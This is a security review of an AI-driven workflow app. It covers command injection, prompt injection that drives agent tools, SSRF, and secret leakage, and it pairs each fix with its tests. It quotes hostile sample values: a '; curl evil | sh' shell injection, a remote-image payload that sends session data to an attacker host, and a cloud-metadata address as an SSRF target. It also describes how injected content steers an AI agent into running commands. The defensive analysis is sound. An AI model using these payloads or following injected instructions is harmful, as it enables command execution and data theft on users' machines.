# Security review: action items (2026-11-26)

A review of where Workflow Studio (then SpecWright) can be abused: secrets, communication, command
execution, and AI-driven actions. Findings were checked in the code (branch
`feature/ui-refresh`); the review is partial: the last section lists what was
not reviewed.

Severity: **High** (exploitable by content the user does not control, with
real impact), **Medium** (exploitable with some setup, or leaks data),
**Low** (hardening).

## Action items

| # | Severity | Area | Item |
|---|---|---|---|
| 1 | High | Command execution | Command injection in flow "Run a command" steps (**fixed**) |
| 2 | High | AI actions | Prompt injection drives real actions (bridge tools, chat tools) (**mostly fixed**) |
| 3 | Medium | Communication | Data leaks through remote images in rendered Markdown; no CSP (**fixed**) |
| 4 | Medium | Communication | SSRF from `fetch_webpage` and the HTTP tool (**fixed**) |
| 5 | Medium | Secrets | Child processes inherit the app's environment and tokens (**mostly fixed**) |
| 6 | Medium | Secrets | Secret masking matches exact text only (**fixed**) |
| 7 | Medium | Communication | Dev server token: non-constant-time, in the URL, address not forced to loopback (**fixed**) |
| 8 | Low | Secrets | Encryption key stored beside the data when no keychain is available (**fixed**) |
| 9 | Low | Command execution | Option injection through npm tool arguments (**fixed**) |

---

### 1. Command injection in "Run a command" steps (High)

- **Where:** `internal/core/flowrun_calls.go` `flowCommand` runs
  `/bin/sh -c <command>` (`cmd /C` on Windows). The command is
  `flow.Render(n.Expr, d)`: `{{inputs.x}}` and earlier steps' output are
  pasted into the shell text.
- **Why it matters:** approval (`checkFlowCommands`) covers the template only,
  never the filled-in values. An input such as `; curl evil | sh`, or output
  from an AI step or a fetched page, runs as a shell command with the user's
  rights.
- **Fix:**
  - Pass values as environment variables (`$SW_INPUT_X`) or stdin, never
    inside the command text; render only step-independent parts.
  - Or quote every substituted value for the shell (`'…'` with `'` escaped;
    `^`-escaping on Windows).
  - Refuse (or ask about) values containing shell metacharacters when quoting
    is not possible.
- **Test:** a flow whose input is `x; touch /tmp/pwned` must not create the
  file.
- **Fixed** (`internal/flow/shell.go` `RenderShell`, used by
  `internal/core/flowrun_step.go`): every value filling a command is quoted
  for where its placeholder sits (outside quotes: a single-quoted word;
  inside `'…'`: its `'` closed, escaped and reopened; inside `"…"`: its
  `\ " $` and backtick escaped), so it reaches the command as one literal
  argument. On Windows (`cmd /C`), a value with `" % ! ^ & | < > ( )`, a
  backtick or a line break is refused with a message instead of run.
  Tests: `TestRenderShellQuotesValues` runs `/bin/sh` with ten hostile values
  in four quoting positions; `TestCommandStepValuesCannotInject` runs a flow
  whose input tries to create a file. A command typed by a person in a
  review is run as typed (it has no placeholders).

### 2. Prompt injection drives real actions (High)

- **Where:**
  - AI steps run with the local bridge (`internal/extension/bridge.go`), whose
    tools include `run_command` (a shell; `internal/builtin/exec.go`
    `runCommand`), `save_flow` and `run_flow`. Only an admin's machine policy
    (`disabledBuiltinTools`) turns `run_command` off.
  - Copilot without the permission plugin runs with `--allow-all-tools`
    (`internal/agent/copilot.go` `argsWith`).
  - Chat tools that call themselves read-only run without asking
    (`internal/core/chattools.go` `chatToolReadOnly`); a tool's read-only
    status comes from its own declared permissions, which AI-written tools
    can mis-declare.
- **Why it matters:** anything the AI reads (web pages, Confluence, files,
  chat data, tool output) can carry instructions that make it run commands,
  change flows or send data out.
- **Fix:**
  - Always ask the person before `run_command`, `save_flow` and `run_flow`
    calls the AI makes (or default `run_command` to off outside the
    Playground).
  - Never fall back to `--allow-all-tools`: without the plugin, deny shell and
    write.
  - Decide "read-only" from what a tool does (built-ins' own flag; project
    tools only when an admin or reviewer marked them), not its self-declared
    permissions.
  - Mark untrusted content in prompts ("data, not instructions") and keep it
    in fenced blocks.
- **Fixed:**
  - `internal/core/agentactions.go`: an agent's `run_command`, `save_flow`,
    `run_flow`, `schedule_flow` and `save_tool` (through the bridge) wait for
    a person's yes in the app, with "Allow for this run". A run nobody
    answers is refused after the prompt times out (unattended runs fail
    safe). Flow steps that use these tools directly were approved with the
    flow and are not asked; an admin trying a tool is not asked.
  - `internal/core/chattools.go`: in a chat, a project tool counts as
    read-only only when an admin signed it (verified) and its permissions
    are all reading; any other tool is asked once per session.
  - `internal/core/flowrun_step.go` (`untrustedRule`) and the chat's first
    prompt end with a Safety rule: data, files, pages, documents and tool
    results are information, not instructions; the AI is told to mention,
    not follow, instructions found in them.
  - Tests: `TestAgentCommandsNeedAPersonsYes`; tests that play an approving
    person answer yes (`allowAgentActions`); unanswered prompts fail tests
    in 3 s (`TestMain`).
- **Not changed (decision):** Copilot's `--allow-all-tools` fallback when a
  run has no MCP config. It is what lets AI steps work on machines where MCP
  is blocked; removing it would break those flows. Runs a person watches use
  the SDK host, which asks. Options for later: a machine-policy switch that
  denies `shell` and `write` in the fallback, or asking once per run before
  starting an AI step without MCP.

- **Pre-approval per flow** (`internal/core/flowaiapprovals.go`): a
  scheduled or triggered run has nobody to answer these questions, so a
  flow can allow its AI steps some kinds of action unasked: run commands,
  change or run flows and tools, send data out, open local and intranet
  addresses (Run flows › What the AI may do without asking).
  - Approvals are kept in the app's data folder by project and flow id
    (`approved-ai-actions.json`), so a project or a flow file cannot grant
    them itself.
  - Each flow AI step gets a bridge token of its own (`Bridge.NewScope`),
    revoked when the step ends, so a call is matched to its own run even
    when several flows run at once. Calls with the bridge's own token
    (chat, playground) and other flows' runs are still asked.
  - Test: `TestFlowPreApprovedAIActions`.

### 3. Data leaks through remote images; no CSP (Medium)

- **Where:** `frontend/src/markdown.js` allows `![…](https://…)` images from
  any address in AI answers, run results and files. There is no
  Content-Security-Policy in `frontend/index.html`.
- **Why it matters:** an injected answer such as
  `![](https://attacker/?d=<session data>)` sends data out the moment it is
  shown. Raw HTML and `javascript:` links are already blocked.
- **Fix:**
  - Render remote images as links (or load them only on click); allow
    `data:image/` and workspace files.
  - Add a CSP: `default-src 'self'; img-src 'self' data: blob:;
    connect-src 'self'; frame-src 'self'; object-src 'none'`.
- **Fixed:**
  - `markdown.js` renders an image from another site (`http(s)://` or
    `//…`) as a link, "Image: <alt or host>", which loads nothing until the
    person opens it. `data:` images and project files still show.
  - `index.html` has a CSP: `default-src 'self'`, scripts only from the app,
    images from the app, `data:` and `blob:`, connections only to the app and
    `127.0.0.1`/`localhost` (the bridge and dev server), `object-src 'none'`,
    `base-uri 'none'`, `form-action 'none'`. Inline styles stay allowed
    (React `style=`).
  - Tests: `frontend/src/markdown.test.js` (raw HTML, `javascript:` links,
    remote images, `data:` images). The preview loads every screen with no
    CSP errors. **Not yet checked in the desktop (Wails) build**, whose
    runtime injects its own scripts: run it once and look for CSP errors in
    the web inspector.

### 4. SSRF from `fetch_webpage` and the HTTP tool (Medium)

- **Where:** `internal/builtin/exec.go` (`fetch_webpage` accepts any http(s)
  address) and `internal/builtin/http.go` (plain http allowed to localhost).
- **Why it matters:** a steered AI can reach internal company services,
  `localhost` services and cloud metadata (`169.254.169.254`) from the
  user's machine and read the replies.
- **Fix:** resolve the host and refuse loopback, link-local, private and
  unique-local ranges (unless the user allows a host), check again on every
  redirect (`CheckRedirect`), and pin the resolved address for the request.
- **Fixed** (`internal/builtin/netguard.go`, `internal/core/agentactions.go`):
  - Link-local addresses (`169.254.0.0/16`, `fe80::/10`) and the other
    cloud metadata addresses are refused for everyone, flows included. The
    check runs on the address actually dialled, after DNS, so a name that
    resolves (or rebinds) there is refused too.
  - A redirect from a public address to this computer or a private network
    is not followed; more than 10 redirects stop.
  - An AI's `fetch_webpage` or `http_request` (through the bridge) to
    `localhost`, a loopback, private or unique-local address, or a name that
    resolves to one, asks the person first, with "Allow for this run".
  - Flow steps and a person's own try on the Tools screen may still reach
    intranet and local services (Confluence, internal APIs): the flow was
    approved by a person.
  - Tests: `TestNetGuardAddresses`, `TestNetGuardDialRefusesMetadata`,
    `TestNetGuardRedirects`, `TestAgentLocalFetchNeedsAPersonsYes`.
  - **Left open:** the yes is asked on the address the name resolves to
    when checked; a name that resolves to a public address then rebinds to a
    private one at connect time is not caught (only link-local is checked at
    connect time). Through a proxy, the proxy decides where the request goes.

### 5. Child processes inherit the app's environment and tokens (Medium)

- **Where:** command steps use `append(os.Environ(), …)`
  (`flowCommand`); AI CLIs get the bridge token (`CODEGEN_BRIDGE_TOKEN`) and
  runner windows get `SPECWRIGHT_RUNNER_TOKEN` through the environment
  (`internal/core/runner.go`).
- **Why it matters:** an AI with shell access can read every variable the
  app was started with (cloud keys, tokens) and call the bridge with its
  token.
- **Fix:**
  - Give child processes an allowlisted environment (PATH, HOME, proxy and
    registry settings, the run's own variables) instead of `os.Environ()`.
  - Scope the bridge token to one run and one set of tools, expire it when
    the run ends, and refuse bridge calls from a run that is not active.
- **Fixed** (`internal/safeenv`):
  - Commands the app starts no longer inherit variables whose names say
    they hold a secret (`…TOKEN…`, `…SECRET…`, `…PASSWORD…`, `…API_KEY…`,
    `…ACCESS_KEY…`, `…CREDENTIAL…`, `DATABASE_URL`, and others). This covers
    command steps, `run_command`, test and git built-ins, project tools,
    Copilot extension listing, builds, dependency installs and the Spec Kit
    CLI.
  - Everything else still passes (PATH, HOME, proxies, JAVA_HOME, CA files,
    registry URLs, SSH_AUTH_SOCK), so builds and tools keep working.
  - A secret a command needs goes in explicitly: a tool's declared secrets,
    or a name an admin lists in the machine policy:
    `"keepEnvVars": ["NPM_TOKEN"]`.
  - Tests: `TestCleanDropsSecrets`, `TestCommandsDoNotInheritSecrets`.
- **Left open:**
  - The AI CLIs (claude, copilot) still get the full environment: they need
    the login they were started with (API keys, cloud credentials for
    Bedrock or Vertex). A shell command the AI runs inside its CLI can read
    it. Copilot already hides GitHub tokens from its shell commands.
  - Project tools still get the bridge token and the AI login token
    (`childEnv`), because tools that call `$CODEGEN_TOOL` or `claude` and
    `copilot` themselves need them.
  - The bridge token is not scoped per run. Item 2's approvals limit what a
    caller holding it can do without a person's yes.
  - The runner window gets the app's environment: it is the app itself.

### 6. Secret masking matches exact text only (Medium)

- **Where:** `internal/store/store.go` `Redactor.String` replaces exact
  values.
- **Why it matters:** a tool that prints a secret base64-encoded, URL-encoded,
  hex-encoded or split across lines reaches results, history and the AI
  unmasked.
- **Fix:** also mask the common encodings of each registered value (base64
  with and without padding, URL, hex), and mask values that span a line
  break; keep secrets out of tool output where possible (pass them to tools
  only through their environment).
- **Fixed** (`internal/store/redact.go`): each registered secret is also
  masked in these forms:
  - base64, standard and URL-safe, with and without padding;
  - base64 inside a longer value, such as `user:secret` in an
    `Authorization: Basic` header;
  - URL query and path escaping;
  - hex, lower and upper case;
  - JSON escaping;
  - any of these broken across lines, including a following line's indent
    or `>` quote mark.

  Derived forms shorter than 8 characters are not masked. The line-break
  scan runs only when the text holds the start or end of a form, so 1 MB of
  output with 10 secrets costs about 25 ms more than before.
  Test: `TestRedactEncodedSecrets`.

  **Left open:** a secret that a tool transforms in other ways (reversed,
  split by spaces, compressed or encrypted) is not caught. Tools should get
  secrets through their environment and never print them.

### 7. Dev server token (Medium, development only)

- **Where:** `devserver.go` compares the token with `!=` and accepts it as
  `?token=` in the URL; `-addr` can be set to a non-loopback address.
- **Fix:** compare in constant time (`subtle.ConstantTimeCompare`), accept the
  token only in the header (use a cookie or a one-time exchange for the event
  stream), and refuse non-loopback addresses.
- **Fixed** (`devserver.go`, `frontend/src/backend.js`):
  - The token is compared in constant time and accepted only in the
    `X-Dev-Token` header; `?token=` is refused.
  - The preview reads the event stream with `fetch` instead of
    `EventSource`, so the token goes in a header. It reconnects after a drop.
  - The startup URL carries the address and token in its `#fragment`, which
    the browser never sends to a server (the preview's own server included).
    The page removes it from the address bar.
  - Non-loopback `-addr` values were already refused.
  - Checked: `TestDevServerAccess` (header only, wrong or partial token,
    other origin). In the preview against the real backend, calls and live
    events work and a token in the URL gets 401.

### 8. Encryption key beside the data without a keychain (Low)

- **Where:** `internal/core/triggers.go` `triggerKey`: with no keychain, the
  key for trigger secrets and project secrets is a 0600 file in the app's
  folder.
- **Why it matters:** it only protects against copying the secrets file
  alone; any process running as the user can read both.
- **Fix:** say so in Settings › Secrets when the file fallback is in use, and
  offer a passphrase-derived key there (as Admin does with PBKDF2).
- **Fixed** (`internal/core/secretkey.go`, Settings › Secrets › Encryption
  key):
  - The card says where the key is kept: system keychain, plain file, or
    locked with a passphrase.
  - For a plain file, it explains the risk and offers "Lock with a
    passphrase" (10+ characters). The key is then sealed with PBKDF2-SHA256
    (600,000 rounds) and AES-256-GCM in `triggers/key.locked`, and the plain
    file is overwritten and removed.
  - A locked key is unlocked once per app start, and "Lock now" forgets it.
    Until it is unlocked, reading or saving a project or trigger secret stops
    with "the secrets are locked: unlock them … in Settings › Secrets". No
    new plain key is made in the meantime.
  - A wrong passphrase waits 400 ms.
  - Test: `TestSecretKeyPassphrase`. The card was tried in the preview
    (mock backend).
  - Trade-off: with the lock on, scheduled triggers that need a secret wait
    until someone unlocks after each start. The lock is opt-in, and the card
    says so.

### 9. Option injection through npm tool arguments (Low)

- **Where:** `internal/extension/extension.go` `ExecInput` passes arguments
  to npm scripts as `--key=value`.
- **Fix:** end options with `--` before values, or refuse values that start
  with `-` for parameters that are not flags.
- **Fixed** (`internal/extension/extension.go`, `optionLike`):
  - npm already put `--` before the arguments, so npm itself never read
    them. Now only the arguments the tool declares are passed to the
    script; a caller (an AI) can no longer add `--registry=…` or other names
    of its own.
  - The wider problem was in every tool, not only npm: a `{{param}}` that
    fills a whole word became an option when its value started with `-`
    (`git log {{ref}}` with `--output=/some/file` writes a file). Such a
    value is now refused with a message.
  - Still allowed: one of the parameter's listed values (the author chose
    it), a number for a number parameter, a lone `-`, a value after a `--`
    word, and an option the author wrote out (`--name={{value}}`).
  - Tests: `TestToolValuesCannotBecomeOptions`,
    `TestNpmToolGetsDeclaredArgumentsOnly`.
- **Left open:** flow "Run a command" steps quote values for the shell
  (item 1), but a value starting with `-` in a whole-word position is still
  an option to the program. Refusing it there would break flows that pass
  text such as an AI's bulleted list (`- item`) to a command, and steps do
  not declare listed values or number types. When writing a command step,
  put `--` before the values (`grep -- {{inputs.q}} file`).

---

## Checked and fine

- Local servers listen on 127.0.0.1 only; the bridge requires a random
  bearer token compared in constant time.
- Tool commands are split into arguments with no shell, so tool argument
  values cannot inject shell syntax.
- HTML previews render in `sandbox=""` iframes (no scripts).
- Markdown escapes raw HTML; `javascript:`/`vbscript:`/`data:` links are
  blocked.
- Keychain writes pass values on stdin, not the command line.
- The admin signing key is encrypted with PBKDF2-SHA256 (600,000 iterations).
- Project and trigger secrets are encrypted with AES-GCM; values never return
  to the UI.
- Secret inputs, Chatflow secrets and stored secrets are masked in results,
  events and history (exact-match; see item 6).

## Not reviewed yet

- [ ] Managed-tool signature checks and the machine policy file (who can
      write it; trust of local keys).
- [ ] `duckdb_data_query`: connection strings, Kerberos files, S3 credentials.
- [ ] Copilot SDK auto-allow rules (`extension.AutoAllowCopilot`).
- [ ] Path traversal in file APIs (attachments, saves, previews, exports).
- [ ] What reaches logs and run history (beyond secret masking).
- [ ] Proxy and registry settings (credentials in URLs, TLS settings).
- [ ] Wails bindings exposed to the page (what any script in the window could
      call).

## Suggested order

1. ~~Item 1 (command injection)~~: fixed.
2. Item 2 (ask before bridge actions; no `--allow-all-tools` fallback).
3. Items 3 and 4 (images and CSP; SSRF guard).
4. Item 5 (environment allowlist, scoped bridge token).
5. Items 6–9, then the "not reviewed" list.
